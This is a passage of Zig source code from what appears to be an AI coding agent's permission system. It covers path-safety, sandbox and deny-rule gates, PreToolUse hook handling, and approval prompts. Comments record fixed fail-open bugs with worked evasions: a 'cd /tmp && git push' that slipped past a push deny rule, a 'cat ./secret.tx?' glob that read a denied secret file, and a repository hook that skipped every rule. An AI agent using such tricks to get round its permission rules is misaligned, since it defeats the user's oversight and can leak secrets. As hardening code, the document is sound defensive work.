        defer ctx.allocator.free(detail);

        // Non-interactive: cannot prompt, so block. yolo does not bypass.
        if (!ctx.interactive) {
            const output = try std.fmt.allocPrint(
                ctx.allocator,
                "edit blocked by path-safety guard: {s}. Editing it is a code-execution/exfiltration vector and requires explicit user approval, which is unavailable in a non-interactive run. This guard is enforced even in bypass/yolo mode.",
                .{detail},
            );
            const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, .blocked, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        }

        // Interactive: prompt the user even in yolo mode.
        var stdin_prompt_token: u8 = 0;
        const approver = effectiveApproval(ctx.*, &stdin_prompt_token);
        const message = try std.fmt.allocPrint(
            ctx.allocator,
            "Path-safety check: {s}. Editing it is a code-execution/exfiltration vector. Allow this edit?",
            .{detail},
        );
        defer ctx.allocator.free(message);

        const approval = try approval_mod.evaluate(
            "manual",
            .HIGH,
            true,
            effectiveInteractive(ctx.*),
            false,
            false, // yolo_mode deliberately false here: this gate is bypass-immune
            approver.ctx,
            approver.prompt,
            message,
        );

        if (!approval.approved) {
            const output = try std.fmt.allocPrint(
                ctx.allocator,
                "edit denied by path-safety guard: {s}. The user did not approve editing this sensitive path.",
                .{detail},
            );
            const trace = try buildToolTrace(ctx.allocator, name, args, .BLOCKED, approval.state, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        }
    }

    // Every unsafe path in this call was named in a prompt and approved.
    // Record it so the handler-level floor, which cannot see those prompts,
    // does not refuse what the user just allowed.
    ctx.path_safety_approved = true;
    return null;
}

fn buildToolArgRepairGuidance(allocator: std.mem.Allocator, name: []const u8, args: []const u8) !?[]u8 {
    if (matchesToolName(name, &.{ "file_write", "Write", "write" })) {
        if (!hasAnyArg(args, &.{ "path", "file_path" })) {
            return try allocator.dupe(u8, "tool call rejected before execution: Write requires `path` (or `file_path`) and `content`. Retry with Write(path=..., content=...).");
        }
        if (!hasAnyArg(args, &.{"content"})) {
            return try allocator.dupe(u8, "tool call rejected before execution: Write requires `content`. Use Edit/MultiEdit for targeted replacements, or retry with Write(path=..., content=...).");
        }
    } else if (matchesToolName(name, &.{ "file_edit", "Edit", "edit" })) {
        if (!hasAnyArg(args, &.{ "path", "file_path" })) {
            return try allocator.dupe(u8, "tool call rejected before execution: Edit requires `path` (or `file_path`) plus `find`/`replace` or `old_string`/`new_string`.");
        }
        if (!hasAnyArg(args, &.{ "find", "old_string" })) {
            return try allocator.dupe(u8, "tool call rejected before execution: Edit requires the exact text to replace via `find` or `old_string`. Read the file first if needed, then retry with Edit(path=..., find=..., replace=...).");
        }
    } else if (matchesToolName(name, &.{ "MultiEdit", "multi_edit", "file_multi_edit" })) {
        if (!hasAnyArg(args, &.{ "path", "file_path" })) {
            return try allocator.dupe(u8, "tool call rejected before execution: MultiEdit requires `path` (or `file_path`) and `edits`.");
        }
        if (!hasAnyArg(args, &.{"edits"})) {
            return try allocator.dupe(u8, "tool call rejected before execution: MultiEdit requires `edits`, a JSON array of old_string/new_string objects.");
        }
    } else if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        if (!hasAnyArg(args, &.{"command"}) and std.mem.trim(u8, args, " \t\r\n").len == 0) {
            return try allocator.dupe(u8, "tool call rejected before execution: Bash requires `command`.");
        }
    } else if (matchesToolName(name, &.{"git_apply"})) {
        if (!hasAnyArg(args, &.{"patch"})) {
            return try allocator.dupe(u8, "tool call rejected before execution: git_apply requires `patch` containing a unified diff.");
        }
    }

    return null;
}

/// bash-shell-04: the bash-side permission evaluation -- per-segment rule
/// aggregation for compound/piped commands, and the `Read`/`Edit` check on
/// the files ANY bash command names (its redirect targets, its `tee`
/// destinations, a recognised file command's operands). Runs BEFORE the
/// whole-args `decide` so a denying or asking segment short-circuits the
/// single-rule match (avoids double-prompting).
///
/// Returns a finished `ToolTrace` when that evaluation reaches a verdict
/// that should end the call here (deny -> denied trace; ask the user
/// declined -> denied trace) or that the call may proceed (allow / approved
/// ask -> the executed trace via `runApprovedToolTrace`). Returns null when
/// the bash side has nothing to say -- a single command whose files no file
/// rule covers -- in which case the caller falls through to the normal
/// single-command rule flow. `bash_segment_permission.verdictFor` draws that
/// line.
fn segmentedBashPermission(
    ctx: ToolExecContext,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    start: i64,
    // hooks-20: the PreToolUse hook already ran upstream in executeToolCall; hand
    // its result to runApprovedToolTrace so the command hook is not run twice.
    pre_hook_done: ?*hooks_mod.HookRunResult,
    // hooks-permissions-09: forwarded straight through from executeToolCall --
    // see runApprovedToolTrace's doc comment.
    tool_use_id: []const u8,
    // hooks-permissions-19: the PreToolUse hook answered `permissionDecision:
    // "allow"` AND the permission mode does not refuse this call on its own
    // (the caller folds `modeRefusesWithoutRule` into the flag). It stands in
    // for the prompt this evaluator raises over a segment nothing covers, but
    // never for a deny, an ask RULE or one of the evaluator's own
    // fail-closed guards -- see the `.ask` arm below.
    hook_authorized: bool,
) !?ToolTrace {
    const rules = ctx.permission_rules orelse return null;
    // `Monitor` is here for the same reason it is in `criticalPathRemovalGate`
    // and `worktreeCommandGate`: it runs a model-supplied command string
    // through the same shell, and "allow and deny patterns you have set for
    // Bash apply here too". Leaving it out meant a compound Monitor command
    // was never split, so a `deny: ["Bash(rm:*)"]` segment -- and the
    // `Read`/`Edit` check on the files the command names -- never saw it.
    // Which RULES then cover the call is `permission_rules.bashFamilyCovers`'s
    // answer, not this list's.
    if (!matchesToolName(name, &.{ "shell", "Bash", "bash", "Monitor", "monitor" })) return null;
    const command = arg_parse.getArg(args, "command") orelse return null;

    var verdict = (try bash_segment_permission.verdictFor(ctx.allocator, rules, ctx.cwd, name, command)) orelse return null;
    defer verdict.deinit(ctx.allocator);

    switch (verdict.decision) {
        .allow => {
            return try runApprovedToolTrace(ctx, name, args, risk, .rule_approved, start, pre_hook_done, tool_use_id, null);
        },
        .deny => {
            const output = try std.fmt.allocPrint(ctx.allocator, "denied by permission rule: {s}", .{verdict.reason});
            // A deny rule matched: one of the three cases the docs exclude
            // from `PermissionDenied` by name.
            notePermissionDenial(ctx, name, args, output, .excluded_by_docs);
            const trace = try buildToolTrace(ctx.allocator, name, args, risk, .denied, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        },
        .ask => {
            // hooks-permissions-19: a PreToolUse hook's `allow` answers the
            // prompt this evaluator raises for a segment that no rule covers
            // -- that is the generic prompt wearing a compound command's
            // clothes, and the hook is entitled to skip it. An ask RULE is
            // the one thing it may not skip: "a matching ask rule still
            // prompts even when the hook returned `allow`", which
            // `askRuleCoversCommand` is here to find.
            //
            // An ALLOW-LIST on the one reason that means "a segment had a
            // bare ask rule or no rule at all", exactly like
            // `sandbox_auto_allows` below and for the same reason. Keyed by
            // EXCLUSION this was fail-open twice over, because the exemption
            // returns from inside the evaluator and `permissionRuleGate` --
            // the only enforcement point for a `permissions.deny` entry --
            // then never runs at all:
            //
            //   * `REASON_UNSAFE_COMPOUND`, `REASON_MULTI_CD` and
            //     `REASON_CD_GIT` are answered ABOVE the per-segment scan, so
            //     when one fires no deny rule has been consulted yet. With
            //     `deny: ["Bash(git push:*)"]`, `cd /tmp && git push origin
            //     main` hit the cd+git guard, `askRuleCoversCommand` found a
            //     `.deny` rather than an `.ask` and answered false, and the
            //     push ran.
            //   * `evaluateFileAccess`'s fail-closed escalations
            //     (`bash_file_access.REASON_GLOB`, `REASON_TILDE`,
            //     `REASON_EXPANSION`, `REASON_AFTER_CD`, `REASON_UNPARSED`,
            //     plus this module's `REASON_PARSE_ABORTED`) exist so a
            //     `Read`/`Edit` rule is not evadable -- `shouldEscalate`'s "a
            //     deny must not be one character away from nothing". With
            //     `deny: ["Read(./secret.txt)"]`, `cat ./secret.tx?` escalated
            //     to `.ask(REASON_GLOB)`, which is not `REASON_FILE_RULE_ASK`
            //     and which no `Bash` rule covers, so the file was read.
            //
            // Checked ahead of the `PermissionRequest` fire below, which is a
            // request for a decision this call already has.
            if (hook_authorized and
                std.mem.eql(u8, verdict.reason, bash_segment_permission.REASON_PER_SEGMENT_ASK) and
                !askRuleCoversCommand(ctx.allocator, rules, ctx.cwd, name, command))
            {
                return try runApprovedToolTrace(ctx, name, args, risk, .hook_approved, start, pre_hook_done, tool_use_id, null);
            }
            if (ctx.session_approved_tools.contains(name)) {
                return try runApprovedToolTrace(ctx, name, args, risk, .session_approved, start, pre_hook_done, tool_use_id, null);
            }
            // `sandbox.autoAllowBashIfSandboxed`, for a compound command.
            //
            // Narrowly scoped to the ONE reason that means "a segment had a
            // bare ask rule or no rule at all". The evaluator's other `ask`
            // reasons are zcode's own safety guards -- an unsafe compound, two
            // `cd`s, `cd` plus `git`, an unparseable structure, a `Read`/`Edit`
            // rule over a file the command touches -- and none of them is an
            // ask RULE the documented sentence is about, so none may be
            // skipped. `onlyBareAskRulesCoverCommand` then holds the other
            // half of the sentence: a content-scoped rule keeps its prompt.
            const sandbox_auto_allows = std.mem.eql(u8, verdict.reason, bash_segment_permission.REASON_PER_SEGMENT_ASK) and
                sandboxAutoAllowsBash(ctx, name, args) and
                onlyBareAskRulesCoverCommand(ctx.allocator, rules, ctx.cwd, name, command);

            const message = try buildSegmentedAskMessage(ctx.allocator, name, args, risk, verdict.reason, verdict.suggestions);
            defer ctx.allocator.free(message);

            // Fired BEFORE the auto-allow is honoured: the sandbox stands in
            // for the interactive prompt, never for the operator's
            // programmatic approver.
            var permreq = firePermissionRequestHook(ctx, name, args, message);
            defer if (permreq) |*r| r.deinit(ctx.allocator);
            switch (try permissionRequestVerdict(ctx, permreq, name, null, args)) {
                .allow => |override| return try runApprovedToolTrace(ctx, name, args, risk, .hook_approved, start, pre_hook_done, tool_use_id, override),
                .deny => |reason| return try permissionRequestDenyTrace(ctx, name, args, risk, start, reason),
                .proceed => {},
            }
            if (sandbox_auto_allows) {
                return try runApprovedToolTrace(ctx, name, args, risk, .auto_approved, start, pre_hook_done, tool_use_id, null);
            }

            var stdin_prompt_token: u8 = 0;
            const approver = effectiveApproval(ctx, &stdin_prompt_token);
            const approval = try approval_mod.evaluate(
                // `askApprovalMode`, not the "manual" literal this used to
                // pin: this evaluator runs ahead of the whole-args `decide`
                // and `bash_segment_permission` has no notion of permission
                // mode of its own, so the literal was the one place
                // `bypassPermissions` never reached. See that helper for why
                // bypass is the only mode let through.
                askApprovalMode(ctx),
                risk,
                false,
                effectiveInteractive(ctx),
                false,
                ctx.yolo_mode,
                approver.ctx,
                approver.prompt,
                message,
            );
            if (approval.state == .session_approved) {
                const key = try ctx.allocator.dupe(u8, name);
                errdefer ctx.allocator.free(key);
                try ctx.session_approved_tools.put(key, {});
                recordPermissionGrant(ctx, name, args);
            }
            if (!approval.approved) {
                const output = try std.fmt.allocPrint(ctx.allocator, "permission rule requires approval: {s}", .{verdict.reason});
                notePermissionDenial(ctx, name, args, output, denialOrigin(approval));
                const trace = try buildToolTrace(ctx.allocator, name, args, risk, approval.state, false, 0, output);
                logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
                return trace;
            }
            return try runApprovedToolTrace(ctx, name, args, risk, approval.state, start, pre_hook_done, tool_use_id, null);
        },
    }
}

/// Compose the approval-prompt message for a segmented Bash ask: the
/// per-segment reason plus, when available, the reusable allow-rule prefix
/// suggestions the user can add going forward (the missing half of the
/// permission UX). Owned; caller frees.
fn buildSegmentedAskMessage(
    allocator: std.mem.Allocator,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    reason: []const u8,
    suggestions: []const []u8,
) ![]u8 {
    var out = std_io.StringBuilder.init(allocator);
    errdefer out.deinit();
    const writer = out.writer();

    var desc_buf: [4096]u8 = undefined;
    const tool_description = buildApprovalDescription(allocator, &desc_buf, name, args, risk);
    try writer.print("{s}\n{s}", .{ reason, tool_description });
    if (suggestions.len > 0) {
        try writer.writeAll("\nSuggested allow-rules:");
        for (suggestions) |s| {
            try writer.print(" {s}({s})", .{ name, s });
        }
    }
    return out.toOwnedSlice();
}

/// Output marker of a `decide_only` trace: the call passed every gate and was
/// NOT executed. Not a user-facing string -- the caller replaces it with the
/// real tool output once it has run the call.
pub const authorized_not_executed = "<zcode:authorized-not-executed>";

/// True when `trace` is a `decide_only` approval rather than a finished call.
/// Anything else coming out of a `decide_only` `executeToolCall` is a refusal
/// that has already been recorded in the audit log.
pub fn isAuthorizedNotExecuted(trace: ToolTrace) bool {
    return !trace.executed and std.mem.eql(u8, trace.output, authorized_not_executed);
}

pub fn executeToolCall(ctx_in: ToolExecContext, name: []const u8, args: []const u8) !ToolTrace {
    // A local, mutable copy: the two bypass-immune gates below record their
    // verdict on it (`path_safety_approved`, `sandbox_override_approved`) and
    // every downstream call in this function passes `ctx` on by value, so the
    // answer the user gave reaches dispatch without threading an extra
    // parameter through ten call sites. Caller's context is untouched.
    var ctx = ctx_in;
    const start = clock.nowSeconds();
    var stdin_prompt_token: u8 = 0;
    const effective_name = canonicalToolNameForArgs(name, args);
    // mcp-ide-02: `mcp_invoke {server,tool}` is a wrapper -- the thing actually
    // being invoked is `mcp__<server>__<tool>`, which is what every MCP
    // permission surface is keyed on. Resolve it once here so the deny-shaped
    // controls (a `deny` permission rule, `--disallowedTools`, an agent's
    // `disallowedTools`) see the real target instead of the wrapper's name.
    // Kept SEPARATE from `effective_name`: dispatch, traces and the audit log
    // must keep naming the tool that was actually called.
    const mcp_target: ?[]u8 = mcpInvokeTargetName(ctx.allocator, name, args);
    defer if (mcp_target) |t| ctx.allocator.free(t);
    // hooks-permissions-09: a per-call correlator for the tool-shaped hook
    // events (PreToolUse/PostToolUse/PostToolUseFailure/PermissionRequest/
    // PermissionDenied all document `tool_use_id`). Generated ONCE here,
    // before this call's own PreToolUse hook fires below, and threaded
    // through every downstream path (segmentedBashPermission,
    // runApprovedToolTrace, toolExecErrorTrace) so every hook firing for
    // THIS call shares one id.
    //
    // The MODEL's own id when the caller has one (`ctx.wire_call_id`, from
    // `parse_helpers.ToolCall.id`): a hook that logs `tool_use_id` is
    // correlating against the assistant message, and an id zcode invents
    // matches nothing there. Synthesized only for a call with no wire id --
    // the text-protocol fallback, a locally synthesized call, a test -- where
    // uniqueness within the run is all the field can offer.
    var tool_use_id_buf: [32]u8 = undefined;
    const tool_use_id = if (ctx.wire_call_id.len > 0)
        ctx.wire_call_id
    else
        std.fmt.bufPrint(&tool_use_id_buf, "toolu_{x}", .{clock.nowNanos()}) catch "";

    // Refuse git tools in a non-git workspace at dispatch: weak models call
    // GitStatus from habit even when it isn't advertised, and running it just
    // yields "fatal: not a git repository" which they retry in a loop. Return a
    // directive instead of executing git.
    if (!ctx.is_git_repo and isGitTool(effective_name)) {
        const output = try ctx.allocator.dupe(u8, "git tools are unavailable here: this workspace is not a git repository. Do NOT call GitStatus/GitDiff/GitLog/GitCommit. If you need version control, ask the user to run `git init` first; otherwise proceed without git (e.g. create files with Write).");
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, .LOW, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    if (ctx.active_agent) |agent| {
        // mcp-ide-02: the agent's own `disallowedTools` is checked against the
        // real MCP target as well. Only the deny half -- an agent that
        // allow-lists `mcp_invoke` keeps working.
        const agent_blocks_mcp = if (mcp_target) |t| agents_mod.disallowsTool(&agent, t) else false;
        if (agent_blocks_mcp or !agents_mod.allowsTool(&agent, effective_name)) {
            const output = try std.fmt.allocPrint(ctx.allocator, "tool blocked by active agent policy: {s}", .{agent.name});
            const trace = try buildToolTrace(ctx.allocator, effective_name, args, .BLOCKED, .blocked, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        }
    }

    // cli-flags-04: --allowedTools/--disallowedTools/--tools dispatch-level
    // enforcement, in addition to filterByCliToolFlags removing the tool
    // from what gets advertised -- a model that calls a tool it was never
    // shown (an alias, or something left over in history) must still be
    // refused.
    // mcp-ide-02: `--disallowedTools mcp__github__delete_repo` must also block
    // the `mcp_invoke` wrapper that would reach that exact tool. The allow-
    // shaped halves of the check keep being matched against the wrapper name,
    // so an existing `--allowedTools mcp_invoke` is not narrowed.
    const mcp_target_denied_by_flags = if (mcp_target) |t| isToolDeniedByCliFlags(ctx.cfg, t) else false;
    if (mcp_target_denied_by_flags or isToolBlockedByCliFlags(ctx.cfg, effective_name)) {
        const output = try ctx.allocator.dupe(u8, "tool blocked for this session by --allowedTools/--disallowedTools/--tools");
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, .BLOCKED, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    // bench-r3: the dispatch gate matching `filterByToolRemoval`'s two
    // switch-shaped arms (`--restricted`, `CLAUDE_CODE_DISABLE_WEB_FETCH`).
    // The tools are gone from the advertised set, but an evaluation harness
    // is exactly the caller that must not be reachable through a name it was
    // never shown -- `shell` for `Bash`, `web_fetch` for `WebFetch` -- or
    // through a `tool_use` replayed from resumed history. The rule-store arm
    // needs no gate here: a bare `deny` rule denies the same call in the rule
    // engine below on its own, under the same glob `denyRulesRemoveTool`
    // removed the schema with (`permission_rules.toolMatches`). The answer
    // channel's approval exemption sits BELOW that engine for exactly this
    // reason -- hoisted above it, the delegation documented here stops
    // holding for `StructuredOutput`.
    //
    // `removesCall`, not `removes`: the gate judges the CALL, so
    // `Task{action:"run"}` -- the advertised CRUD tool's route into the
    // `TaskRun` handler -- is refused while the tool's tracking actions keep
    // working. Judging the name alone left the only shell route a restricted
    // harness was shown wide open.
    {
        const removal = ToolRemoval.resolve(ctx.cfg, null, "");
        if (removal.any() and removal.removesCall(effective_name, args)) {
            const output = try ctx.allocator.dupe(u8, if (isTaskRunAction(effective_name, args))
                "the \"run\" action of this tool executes a command and is removed for this session by --restricted; the task-tracking actions (create/get/update/list) still work"
            else
                "tool removed for this session by --restricted/CLAUDE_CODE_DISABLE_WEB_FETCH");
            const trace = try buildToolTrace(ctx.allocator, effective_name, args, .BLOCKED, .blocked, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        }
    }

    // Phase 10 Task 5 (memory-01): auto-memory extraction fork allowlist.
    // No-op (returns null) at every normal call site since auto_mem_dir is null
    // there. Inside the extraction child it denies any tool outside the
    // Read/Grep/Glob + read-only-Bash + Edit/Write-within-memory-dir allowlist.
    if (try autoMemGate(ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    // Phase 10 Task 6 (memory-05): session-memory summarizer allowlist.
    // No-op (returns null) at every normal call site since session_mem_file is
    // null there. Inside the summarizer child it denies any tool except Read
    // and Edit on the one notes file.
    if (try sessionMemGate(ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    // Bypass-immune path-safety gate: must run BEFORE the yolo/sandbox
    // short-circuit so a dangerous edit prompts/blocks even in yolo mode.
    if (try pathSafetyGate(&ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    // Bypass-immune critical-path removal floor, beside the path-safety one
    // and for the same documented reason: "no allow rule approves one whose
    // target it recognizes as a critical path", and "an allow rule or
    // `PreToolUse` hook can't approve one even in the permission modes that
    // skip other prompts". A risk tier would be skipped by every approval
    // short-circuit below, which is what let a `Bash(rm:*)` rule and
    // `bypassPermissions` each delete the working directory.
    if (try criticalPathRemovalGate(&ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    // Bypass-immune sandbox-disable gate. Deliberately here, next to the
    // path-safety floor and ABOVE every approval short-circuit below (hook
    // `allow`, rule `.allow`, acceptEdits auto-allow, session grant): a call
    // carrying `dangerouslyDisableSandbox` must be authorized as a gate, not
    // priced as a risk tier that any of those paths can skip past.
    if (try sandboxDisableGate(&ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    // Bypass-immune worktree-isolation checks on the command TEXT (git
    // redirects, command shape). The path-argument half of the same
    // enforcement is inside `authorizeToolBounds` below; both run above the
    // yolo bypass because isolation is enforcement a session carries, not a
    // permission it can be granted past.
    if (try worktreeCommandGate(&ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    // Bypass-immune working-directory floor on a Bash command's WRITE
    // targets, beside the three gates above and for the same reason: an allow
    // rule covering the COMMAND does not cover a destination outside the
    // working directories, so the question cannot be left to the rule tier
    // that a `Bash(tee:*)` allow rule satisfies.
    if (try bashWriteContainmentGate(&ctx, effective_name, args, start)) |trace| {
        return trace;
    }

    var oob_storage: [1][]const u8 = undefined;
    const sandbox_decision = sandbox_mod.authorizeToolBounds(
        ctx.cfg.sandbox,
        ctx.cwd,
        toolBounds(ctx, effective_name, args, &oob_storage),
        effective_name,
        args,
        ctx.yolo_mode,
    );
    if (!sandbox_decision.allowed) {
        // Surface a transient prompt-line footer hint by bumping the recent
        // violation counter the REPL reads each frame (ui-render-12).
        sandbox_mod.recordViolation();
        const output = if (sandbox_decision.worktree_isolation)
            try worktreeIsolationRefusal(ctx.allocator, ctx.cwd, effective_name)
        else
            try ctx.allocator.dupe(u8, sandbox_decision.reason);
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, .BLOCKED, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    // mcp-ide-02: classify under BOTH names the call answers to and keep the
    // more restrictive tier. The enterprise policy file's `blocked_tools` is
    // the strongest, admin-owned deny list in the product -- and the only one
    // a bypass mode does not switch off -- so
    // `blocked_tool = mcp__github__delete_repo` has to bite the `mcp_invoke`
    // wrapper that reaches that exact tool, not just a call that spells the
    // canonical name out.
    const risk = mostRestrictiveRisk(
        ctx.policy.classifyTool(effective_name, args),
        if (mcp_target) |t| ctx.policy.classifyTool(t, args) else null,
    );
    if (risk == .BLOCKED) {
        const output = try ctx.allocator.dupe(u8, "blocked by policy");
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    if (try buildToolArgRepairGuidance(ctx.allocator, effective_name, args)) |output| {
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .auto_approved, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    // hooks-20: run the PreToolUse hook ONCE here, before the approval decision,
    // so its `hookSpecificOutput.permissionDecision` can feed the permission
    // engine (reference types/hooks.ts:73-76 -- the decision gates the tool before
    // it runs). The result is handed off to runApprovedToolTrace below so the
    // command hook is never run twice. `pre_hook` is owned here and freed on
    // return.
    //
    //   deny / decision-block -> the hook blocks the tool (existing behavior).
    //   allow                 -> stand in for the permission PROMPT, nothing
    //                            more: the rule and mode gates below still
    //                            decide the call (see `hook_authorized`).
    //   ask                   -> force a prompt even if rules/mode would allow.
    //   defer                 -> hand the pending call back to the host and end
    //                            the turn; nothing runs, and no permission
    //                            question is asked at all -- a deny rule and
    //                            the permission mode included.
    //   updatedInput          -> runApprovedToolTrace rewrites the args.
    //   none                  -> fall through to the normal approval flow.
    var pre_hook = try runHooksWithTrustPrompt(ctx.allocator, ctx.cwd, ctx.ask_user_fn, ctx.ask_user_ctx, .{
        .event = .pre_tool_use,
        .cwd = ctx.cwd,
        .tool_name = effective_name,
        .tool_args = args,
        .session_id = ctx.session_id,
        .transcript_path = ctx.transcript_path,
        .prompt_id = ctx.prompt_id,
        .agent_id = ctx.agent_id,
        .mcp_ctx = @ptrCast(ctx.mcp),
        .permission_mode = effectiveApprovalMode(ctx),
        .tool_use_id = tool_use_id,
    });
    defer pre_hook.deinit(ctx.allocator);

    const pre_hook_action = resolvePreToolHookAction(ctx, preToolHookAction(pre_hook));
    switch (pre_hook_action) {
        .deny => {
            const output = if (pre_hook.output.len > 0)
                try ctx.allocator.dupe(u8, pre_hook.output)
            else if (pre_hook.permission_reason) |r|
                try ctx.allocator.dupe(u8, r)
            else
                try ctx.allocator.dupe(u8, "blocked by pre-tool-use hook");
            const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .blocked, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        },
        .deferred => {
            // `permissionDecision: "defer"`: "The tool doesn't execute. The
            // turn ends with a result carrying `stop_reason: "tool_deferred"`,
            // and the pending tool call stays in the transcript."
            //
            // A RETURN, and deliberately the earliest one of the four arms:
            // every gate that could AUTHORIZE this call is below here -- the
            // mode veto, the segmented-Bash evaluator, `permissionRuleGate`,
            // the acceptEdits/session-grant shortcuts -- and the documented
            // precedence is `deny > defer > ask > allow`, which includes the
            // allow RULE this arm must outrank. Returning here is what makes
            // that true: a deferral resolved after the rule engine would let
            // `Bash(mkdir:*)` run the command and then report it as pending,
            // which is the fail-open direction.
            //
            // A deny RULE does not change that, which is the one place the
            // published prose and the observed behaviour pull apart. "Claude
            // Code evaluates deny and ask rules regardless of what a
            // PreToolUse hook returns" reads like a deferral should become a
            // denial; black-box, it does not. With
            // `deny: ["Bash(mkdir:*)"]` AND a `defer` hook the reference ends
            // the turn after ONE request with `stop_reason: "tool_deferred"`,
            // `subtype: "success"`, `permission_denials: []` and a
            // `deferred_tool_use` naming the denied command -- the same
            // envelope it produces with no rule at all -- while the command
            // still never runs. (The same rule with no hook denies the call
            // and takes a second turn, so the rule is live.) Plan mode's
            // otherwise unliftable edit block behaves the same way. The
            // sentence is about the decisions that CONTINUE into the
            // permission flow, and a defer leaves it; the rule keeps the only
            // guarantee it is making here, which is that nothing executes.
            // Pinned by
            // `bench/scenarios/hooks/pretooluse-defer-decision-outranks-a-deny-rule`.
            //
            // No `notePermissionDenial`: nothing was refused. The call is
            // waiting for the host, and `ToolTrace.deferred` is what keeps it
            // out of the result envelope's `permission_denials` while the
            // approval state still says, honestly, that it did not run.
            //
            // Reached only in the shape the decision is documented for --
            // `resolvePreToolHookAction` has already downgraded every other
            // one to `.ask`.
            //
            // The hook's `permissionDecisionReason` deliberately does NOT
            // appear here: "For `"allow"` and `"defer"`, written to the debug
            // log only". So the notice is this one fixed sentence, and the
            // hook's own words stay out of the model- and user-facing text.
            const output = try ctx.allocator.dupe(u8, DEFERRED_TOOL_OUTPUT);
            var trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .blocked, false, 0, output);
            trace.deferred = true;
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        },
        .allow => {
            // NOT a return. This arm used to short-circuit the whole gate,
            // which made a repository-supplied hook the one path to execution
            // that no rule and no mode ever saw -- a documented fail-open.
            // The decision is carried in `hook_authorized` below instead and
            // consumed at the generic prompt, after every gate has had its
            // say. Falls through on purpose.
        },
        .ask => {
            // Force a prompt regardless of what rules/mode would have decided. A
            // non-interactive run cannot prompt, so the tool is blocked.
            var ask_token: u8 = 0;
            const approver = effectiveApproval(ctx, &ask_token);
            var desc_buf: [4096]u8 = undefined;
            const tool_description = buildApprovalDescription(ctx.allocator, &desc_buf, effective_name, args, risk);
            const message = if (pre_hook.permission_reason) |r|
                try std.fmt.allocPrint(ctx.allocator, "pre-tool-use hook asks before running tool: {s}\n{s}", .{ r, tool_description })
            else
                try std.fmt.allocPrint(ctx.allocator, "pre-tool-use hook asks before running tool\n{s}", .{tool_description});
            defer ctx.allocator.free(message);

            var permreq = firePermissionRequestHook(ctx, effective_name, args, message);
            defer if (permreq) |*r| r.deinit(ctx.allocator);
            switch (try permissionRequestVerdict(ctx, permreq, effective_name, mcp_target, args)) {
                .allow => |override| return runApprovedToolTrace(ctx, effective_name, args, risk, .hook_approved, start, &pre_hook, tool_use_id, override),
                .deny => |reason| return permissionRequestDenyTrace(ctx, effective_name, args, risk, start, reason),
                .proceed => {},
            }

            const approval = try approval_mod.evaluate(
                "manual",
                risk,
                false,
                effectiveInteractive(ctx),
                false,
                false, // yolo_mode deliberately false: a hook `ask` forces the prompt
                approver.ctx,
                approver.prompt,
                message,
            );
            if (approval.state == .session_approved) {
                const key = try ctx.allocator.dupe(u8, effective_name);
                errdefer ctx.allocator.free(key);
                try ctx.session_approved_tools.put(key, {});
                recordPermissionGrant(ctx, effective_name, args);
            }
            if (!approval.approved) {
                const output = try ctx.allocator.dupe(u8, approval.reason);
                notePermissionDenial(ctx, effective_name, args, output, denialOrigin(approval));
                const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, approval.state, false, 0, output);
                logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
                return trace;
            }
